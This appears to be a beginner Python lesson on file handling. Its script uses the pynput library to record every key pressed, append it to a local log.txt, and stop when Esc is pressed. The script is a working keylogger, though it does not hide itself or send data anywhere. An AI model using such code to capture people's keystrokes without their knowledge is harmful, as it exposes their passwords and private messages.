#storing the keystrokes in a text file 
# file handling - how to read , write and append to a file 

# we use a function called as open to open a file,
# if the file doesnt exist it creates that file. 

# Listeners - listens to keystrokes
# Use of the "with"  keyword - Releases memory/resources automatically.
from pynput.keyboard import Listener, Key

def writetofile(key):
    if key == Key.esc:
        return False   # stops listener

    letter = str(key).replace("'", "")

    if letter == 'Key.space':
        letter = ' '
    elif letter in ('Key.shift_r', 'Key.ctrl_l'):
        letter = ''
    elif letter == 'Key.enter':
        letter = '\n'

    with open("log.txt", 'a') as f:
        f.write(letter)

with Listener(on_press=writetofile) as l:
    l.join()
